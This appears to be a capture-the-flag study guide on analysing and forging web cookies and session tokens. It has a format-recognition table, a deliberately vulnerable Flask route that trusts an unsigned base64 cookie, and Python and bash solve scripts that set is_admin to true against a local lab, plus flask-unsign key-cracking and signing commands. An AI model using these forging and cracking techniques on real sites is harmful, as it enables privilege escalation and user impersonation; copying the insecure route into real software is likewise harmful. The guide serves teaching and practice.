# Cookie and Session Analysis

> **Category:** Web · Recon / Auth · **Difficulty:** Beginner → Intermediate · **Lab demo:** `solves/s07_cookie.py` (verified ✔)
> **Related:** [23 Deserialization](../../challenge-types/insecure-deserialization/README.md) · [27 JWT](../../challenge-types/jwt-vulnerabilities/README.md) · [28 Session fixation](../../challenge-types/session-fixation/README.md) · [42 Web crypto](../../challenge-types/web-cryptography-mistakes/README.md)
> **Practice first:** exercise W07 in [EXERCISES.md](../../scripts/lab/EXERCISES.md) (local lab). The worked example below is its solution.

## Overview
- **What:** Identifying what a cookie or session token *is* (opaque ID, encoded data, signed data, encrypted data, serialized object), then testing whether you can read, modify or forge it.
- **Objective:** Elevate privileges (`is_admin`, `role`), impersonate users, or reach a deserialization/crypto bug.
- **Concepts:** Server-side vs client-side sessions; encoding ≠ signing ≠ encryption; cookie attributes (HttpOnly, Secure, SameSite, Domain, Path).
- **Why organisers use it:** Client-side state is a frequent real-world mistake and the doorway to JWT, deserialization and crypto challenges.
- **Difficulty:** Beginner (unsigned base64) to Advanced (cracking signing keys, crypto oracles).

## Recognition
**Identify the cookie format by its first characters.** This decision table saves the most time:

| Cookie looks like | It is | Go to |
|---|---|---|
| 32+ random hex / base64, changes every login | Opaque server-side session ID | [28](../../challenge-types/session-fixation/README.md), predictability checks |
| `eyJ...` (base64 of `{"`) with no dots | Base64 JSON, **unsigned** | this guide |
| `eyJ...`.`eyJ...`.`sig` (3 parts) | **JWT** | [27](../../challenge-types/jwt-vulnerabilities/README.md) |
| `eyJ...`.`XXXX`.`XXXX` or starts with `.eJ` | Flask/itsdangerous signed session | this guide (flask-unsign) |
| `gASV...` / starts `\x80\x04` when decoded | Python **pickle** | [23](../../challenge-types/insecure-deserialization/README.md) |
| `rO0AB...` / `aced0005` | Java serialized object | [23](../../challenge-types/insecure-deserialization/README.md) |
| `O:4:"User":...` / `a:2:{` (or base64 `Tzo`/`YTo`) | PHP serialized | [23](../../challenge-types/insecure-deserialization/README.md) |
| hex/base64 whose decoded length is a multiple of 16 | Block-cipher ciphertext (AES) | [42](../../challenge-types/web-cryptography-mistakes/README.md) |
| `s%3A...` (`s:` prefix) | Express signed cookie (cookie-parser) | crack with wordlist |
| `user=guest` / `admin=0` plain text | Plain values | edit directly |

**Descriptions:** "Cookie monster", "Only admins can see the recipe", "We remember who you are", "Sessions are stateless now!".

## Prerequisites
- **Essential**
  - **Encoding** (base64/hex/URL) hides nothing: anyone can decode and re-encode it.
  - **Signing** (HMAC, JWT HS256, itsdangerous) prevents *modification* without the key, but the payload is still readable.
  - **Encryption** hides *content*; without integrity (a MAC) it may still be modifiable (CBC bit flipping, [42](../../challenge-types/web-cryptography-mistakes/README.md)).
  - Server-side sessions: the cookie is just an ID; the data lives on the server.
- **Helpful**
  - Attributes: `HttpOnly` (JS can't read: matters for XSS), `Secure` (HTTPS only), `SameSite=Lax/Strict/None` (CSRF, [14](../../challenge-types/cross-site-request-forgery/README.md)), `Domain`/`Path` (scope).
  - Flask session = `base64(zlib?(json)).timestamp.signature`; the secret key is in `app.secret_key`.
- **Advanced**
  - Key cracking: `flask-unsign --unsign --cookie '...' --wordlist rockyou.txt`.
  - Session predictability: sequential IDs, time-based tokens, short random values.

## Tools
| Tool | Use | Command | Mistake |
|---|---|---|---|
| DevTools → Application → Cookies | View/edit cookies, flags | F12 | Editing the wrong domain/path cookie |
| `http_inspector.py` | Shows cookies + attributes + **auto-decode guess** | `python3 http_inspector.py URL` | — |
| CyberChef / `encoding_detector.py` | Decode layers | `python3 encoding_detector.py '<cookie>'` | URL-decode first (`%3D` → `=`) |
| flask-unsign | Decode/crack/sign Flask sessions | `pip install flask-unsign` · `flask-unsign --decode --cookie '...'` | Forgetting `--legacy` for old itsdangerous |
| Burp Repeater / curl `-b` | Send modified cookies | `curl -b 'session_data=...' URL` | Sending both old and new cookies |

### Scripts and automation
- **`web/http_inspector.py`** auto-classifies cookies: base64 JSON (`decoded: base64 -> {"user": ...}`), JWT, signed Flask, pickle (`Python pickle (protocol 4)`), PHP serialized, and block-cipher-sized hex. These checks run in the toolkit tests against this lab.
- **Forge helper** (generic base64-JSON cookie):
  ```bash
  python3 -c "import base64,json,sys;d=json.loads(base64.b64decode(sys.argv[1]));d.update(json.loads(sys.argv[2]));print(base64.b64encode(json.dumps(d).encode()).decode())" \
    'eyJ1c2VyIjogImd1ZXN0IiwgImlzX2FkbWluIjogZmFsc2V9' '{"is_admin": true}'
  ```
- **Flask sessions:** `flask-unsign --unsign --cookie "$C" --wordlist rockyou.txt` then `flask-unsign --sign --cookie "{'user':'admin'}" --secret 'found'`.

## Solving workflow
1. **Collect every cookie and token** after login and after each major action. *Run:* `python3 http_inspector.py http://t/login` or DevTools.
2. **Note the attributes.** Missing HttpOnly means XSS can steal it. SameSite=None or missing matters for CSRF.
3. **Classify the value** with the table in B. URL-decode first.
4. **Decode it.** *Run:* `python3 encoding_detector.py '<value>'`. *Expect:* JSON/text means client-side state; random bytes mean an opaque ID or ciphertext.
5. **Look for a signature.** Is there a `.` separator, a trailing hex/base64 chunk, or a second cookie like `session.sig`? If not, it's probably unsigned.
6. **Modify one field** (`"is_admin": true`, `"role":"admin"`, `"user":"admin"`), re-encode **the same way** (same JSON spacing does not matter, but encoding does), send it, and compare the response.
7. **If signed:** try to crack the key (flask-unsign, hashcat for JWT), check whether the signature is even verified (strip it, alter it), and look for the key in leaked source or `.env`.
8. **If opaque:** test predictability (collect several, look for sequences or timestamps) and fixation ([28](../../challenge-types/session-fixation/README.md)).

## Worked example (verified in the local lab)
**Challenge (fictional):** *"Admins get a special dashboard. Our cookies are base64, so they're safe."* Target: `http://localhost:5000/cookie/login`.

**Vulnerable code:**
<!-- BEGIN lab-source routes/recon.py:cookie_dash -->
_Vulnerable code: `challenges/web/scripts/lab/routes/recon.py`_

```python
@bp.get("/cookie/dashboard")
def cookie_dash():
    raw = request.cookies.get("session_data")
    if not raw:
        return "no session\n", 401
    try:
        data = json.loads(base64.b64decode(raw))
    except Exception:
        return "bad session\n", 400
    if data.get("is_admin") is True:
        return f"Welcome admin {data.get('user')}: {FLAGS['07']}\n"
    return f"Welcome {data.get('user')}. Admins see more.\n"
```
<!-- END lab-source routes/recon.py:cookie_dash -->

**Solve script:**
<!-- BEGIN demo-code s07 -->
_File: `challenges/web/scripts/lab/solves/s07_cookie.py`_

```python
"""07 Cookie and session analysis: decode, modify, re-encode an unsigned cookie."""
import base64
import json
import requests
from common import BASE, step, show, find_flag, done

s = requests.Session()
s.get(f"{BASE}/cookie/login")
raw = s.cookies["session_data"]
show("cookie", raw)

step("Looks like base64 (A-Z a-z 0-9 + / =). Decode it")
data = json.loads(base64.b64decode(raw))
show("decoded", data)

step("No signature or MAC appended -> server cannot detect edits. Set is_admin=true")
data["is_admin"] = True
forged = base64.b64encode(json.dumps(data).encode()).decode()
show("forged", forged)

r = requests.get(f"{BASE}/cookie/dashboard", cookies={"session_data": forged})
show("response", r.text)
done(find_flag(r.text))
```
<!-- END demo-code s07 -->

**Actual output:**
<!-- BEGIN demo-output s07 -->
```text
$ python3 solves/s07_cookie.py
cookie: eyJ1c2VyIjogImd1ZXN0IiwgImlzX2FkbWluIjogZmFsc2V9
[*] Looks like base64 (A-Z a-z 0-9 + / =). Decode it
    decoded: {'user': 'guest', 'is_admin': False}
[*] No signature or MAC appended -> server cannot detect edits. Set is_admin=true
    forged: eyJ1c2VyIjogImd1ZXN0IiwgImlzX2FkbWluIjogdHJ1ZX0=
    response: Welcome admin guest: FLAG{unsigned_cookies_are_suggestions}
[+] FLAG: FLAG{unsigned_cookies_are_suggestions}
```
<!-- END demo-output s07 -->

**Interpretation:** `eyJ1c2Vy...` decodes to `{"user": "guest", "is_admin": false}`. There's no dot-separated signature and no companion `.sig` cookie, so nothing can detect tampering. Setting `is_admin` to `true` and re-encoding is accepted.

**Why it works:** The server stored authorization state on the client and trusted it back without any integrity check. base64 is a transport encoding, not protection.

### Kali terminal solution

The same lab challenge solved from a Kali Linux terminal with standard tools (verified: the script below is run by `run_all.py` and must print the flag, see `RESULTS.md`).

<!-- BEGIN demo-kali s07 -->
_File: `challenges/web/scripts/lab/solves/s07_cookie.sh` (run from `solves/`)_

```bash
#!/usr/bin/env bash
# 07 Cookie tampering from a Kali terminal: grab the cookie with curl -c, base64 -d, edit with sed, re-encode.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
T=http://localhost:5000
curl -s -c /tmp/wk/w07.jar $T/cookie/login >/dev/null
raw=$(awk '$6=="session_data"{print $7}' /tmp/wk/w07.jar | tr -d '"')
echo "[*] cookie: $raw -> $(echo "$raw" | base64 -d)"
forged=$(echo "$raw" | base64 -d | sed 's/"is_admin": false/"is_admin": true/' | base64 -w0)
curl -s -b "session_data=$forged" $T/cookie/dashboard | tee /tmp/wk/w07 | head -3
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/wk/w07 | head -1)"
```
<!-- END demo-kali s07 -->

Output of the verified run:

<!-- BEGIN demo-kali-output s07 -->
```text
$ bash solves/s07_cookie.sh
[*] cookie: eyJ1c2VyIjogImd1ZXN0IiwgImlzX2FkbWluIjogZmFsc2V9 -> {"user": "guest", "is_admin": false}
Welcome admin guest: FLAG{unsigned_cookies_are_suggestions}
[+] FLAG: FLAG{unsigned_cookies_are_suggestions}
```
<!-- END demo-kali-output s07 -->

## Troubleshooting and advanced approaches

### Common mistakes and dead ends
- **Not URL-decoding first:** `%3D` is `=` and `%2F` is `/`; base64 decoding fails otherwise.
- **Wrong JSON types:** `"true"` (string) ≠ `true` (boolean). Python's `True` must become JSON `true`.
- **Two cookies with the same name** (different paths): the server reads one, you edited the other.
- **Assuming signed means secure:** test whether the signature is checked at all (delete it, change one char).
- **Dead end:** the cookie is long random bytes, changes on each login, and modification gives "invalid session". It's opaque and secure; look elsewhere.

### Advanced techniques and variations
- **Signature not verified on every route:** one endpoint may decode without verifying.
- **Key reuse:** the Flask `SECRET_KEY` from a leaked `.env`/`.git` ([41](../../challenge-types/container-and-deployment-misconfiguration/README.md)) lets you sign anything, and Flask sessions may contain pickled data in some extensions.
- **Compressed Flask cookies** start with `.`: decompress with zlib after base64url.
- **Cookie tossing / scope:** a cookie set for `.example.com` from a subdomain overrides the parent's.

## Quick reference
| | |
|---|---|
| **Recognise** | any cookie/token beyond a random ID; "stateless", "remember me" |
| **First 3 actions** | `http_inspector.py URL` (auto-decode) · classify with the table in B · flip one field and resend |
| **Tools** | DevTools, http_inspector.py, encoding_detector.py, flask-unsign, CyberChef |
| **Key commands** | `flask-unsign --decode --cookie "$C"` · `echo "$C" \| base64 -d` |
| **Next steps** | JWT → [27](../../challenge-types/jwt-vulnerabilities/README.md) · pickle/Java/PHP → [23](../../challenge-types/insecure-deserialization/README.md) · ciphertext → [42](../../challenge-types/web-cryptography-mistakes/README.md) |
| **Pitfalls** | URL-encoding, JSON booleans, duplicate cookies, untested signature checks |
